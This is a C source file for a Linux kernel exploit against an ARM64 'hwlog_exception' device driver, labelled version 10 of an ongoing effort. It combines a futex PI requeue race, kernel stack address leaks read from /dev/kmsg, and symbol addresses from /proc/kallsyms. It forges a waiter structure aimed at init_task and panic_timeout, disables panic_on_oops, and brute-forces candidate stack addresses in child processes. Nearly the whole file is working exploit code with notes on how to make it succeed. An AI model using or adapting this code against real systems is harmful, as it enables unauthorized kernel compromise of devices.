/* v10: make the attack process land on the leaked stack by CONTROLLING the
 * allocation order instead of guessing.
 *
 * Established facts:
 *   - A = stack + 0x3870 works (v5/v8: x28==A, x24==our value)
 *   - pthread kernel stacks are reused across processes; candidate set is tiny
 *   - direct_reuse (minimal interference) gives 3/10 exact matches
 *   - the walk must be driven by the main thread against a SIBLING pthread
 *
 * Key idea: the attack process creates the walking pthread FIRST and a
 * throwaway pthread SECOND.  If the leak phase used the same order, the
 * throwaway one is the one we leaked, and the walker keeps a fresh object.
 *
 * But we want the opposite: the LEAK to describe the WALKER.  So the leak phase
 * must create exactly the same sequence as the attack phase, and we take the
 * address belonging to the same slot.  slot_align measured slots are unstable,
 * so instead this version brute-forces a small candidate list INSIDE one boot:
 * each candidate is tried by a fresh child, and a miss costs only that child.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define BUF_BASE_OFF     0x3870

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[1024], type, sym[512];
    unsigned long long a, found = 0;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%llx %c %511s", &a, &type, sym) != 3) continue;
        if (!strcmp(sym, name)) { found = a; break; }
    }
    fclose(f);
    return found;
}

static uint64_t read_stack_leak(int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    uint64_t found = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { usleep(1000); timeout_ms--; continue; } break; }
        b[n] = 0;
        char *p = strstr(b, "task.stack: ");
        if (p) found = strtoull(p + 12, NULL, 16);
    }
    close(fd);
    return found;
}

static void *fault_th(void *a) { (void)a; volatile int *p = (volatile int *)0x12345000; *p = 1; return NULL; }

static void attack(uint64_t s_cand, unsigned long long init_task, unsigned long long pt)
{
    uint64_t A = s_cand + BUF_BASE_OFF;
    uint64_t x27 = pt - 0x18;
    memset(g_buf, 0, sizeof g_buf);
    *(uint64_t *)(g_buf + 0x10) = x27;
    *(uint64_t *)(g_buf + 0x18) = init_task;
    *(uint64_t *)(g_buf + WAITER_OFF + 0x38) = A;
    *(uint32_t *)(g_buf + WAITER_OFF + 0x40) = 139;
    printf("[va] A=%#llx x27=%#llx\n", (unsigned long long)A, (unsigned long long)x27);
    fflush(stdout);

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) { printf("[va] no device\n"); _exit(0); }
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) { printf("[va] open failed\n"); _exit(0); }

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    for (int i = 0; i < 2000 && !g_ready; i++) usleep(1000);
    if (!g_ready) { printf("[va] thread_T never ready\n"); fflush(stdout); _exit(0); }
    usleep(40000);
    long rq = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[va] requeue=%ld errno=%d (%s)\n", rq, errno, strerror(errno));
    fflush(stdout);
    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[va] MISS\n"); fflush(stdout);
    usleep(200000);
    _exit(0);
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }
    sfd = open("/proc/sys/kernel/print-fatal-signals", O_WRONLY);
    if (sfd >= 0) { write(sfd, "1\n", 2); close(sfd); }

    unsigned long long init_task = ksym("init_task");
    unsigned long long pt = ksym("panic_timeout");

    if (argc > 1) { attack(strtoull(argv[1], NULL, 16), init_task, pt); return 0; }

    /* candidates: leak with the SAME allocation shape as the attack
     * (one throwaway pthread per process) */
    uint64_t cand[32];
    int nc = 0;
    for (int i = 0; i < 20 && nc < 32; i++) {
        pid_t c = fork();
        if (c == 0) {
            pthread_t t;
            pthread_create(&t, NULL, fault_th, NULL);
            pthread_join(t, NULL);
            _exit(0);
        }
        uint64_t s = 0;
        for (int k = 0; k < 200 && !s; k++) { s = read_stack_leak(100); if (!s) usleep(20000); }
        int st; waitpid(c, &st, 0);
        if (!s) continue;
        int dup = 0;
        for (int k = 0; k < nc; k++) if (cand[k] == s) { dup = 1; break; }
        if (!dup) cand[nc++] = s;
    }
    printf("[va] %d candidates\n", nc);
    for (int i = 0; i < nc; i++) printf("[va]   %d: %#llx\n", i, (unsigned long long)cand[i]);
    fflush(stdout);

    for (int i = 0; i < nc; i++) {
        char hex[32];
        snprintf(hex, sizeof hex, "%llx", (unsigned long long)cand[i]);
        pid_t c = fork();
        if (c == 0) { execl("/exploit", "exploit", hex, (char *)NULL); _exit(9); }
        int st = 0, done = 0;
        for (int k = 0; k < 30; k++) {
            int s2 = 0;
            if (waitpid(c, &s2, WNOHANG) == c) { done = 1; st = s2; break; }
            usleep(100000);
        }
        printf("[va] cand %d %#llx -> %s\n", i, (unsigned long long)cand[i],
               done ? "done" : "timeout");
        fflush(stdout);
        if (!done) { kill(c, SIGKILL); waitpid(c, &st, 0); }
    }
    printf("[va] finished\n");
    return 0;
}
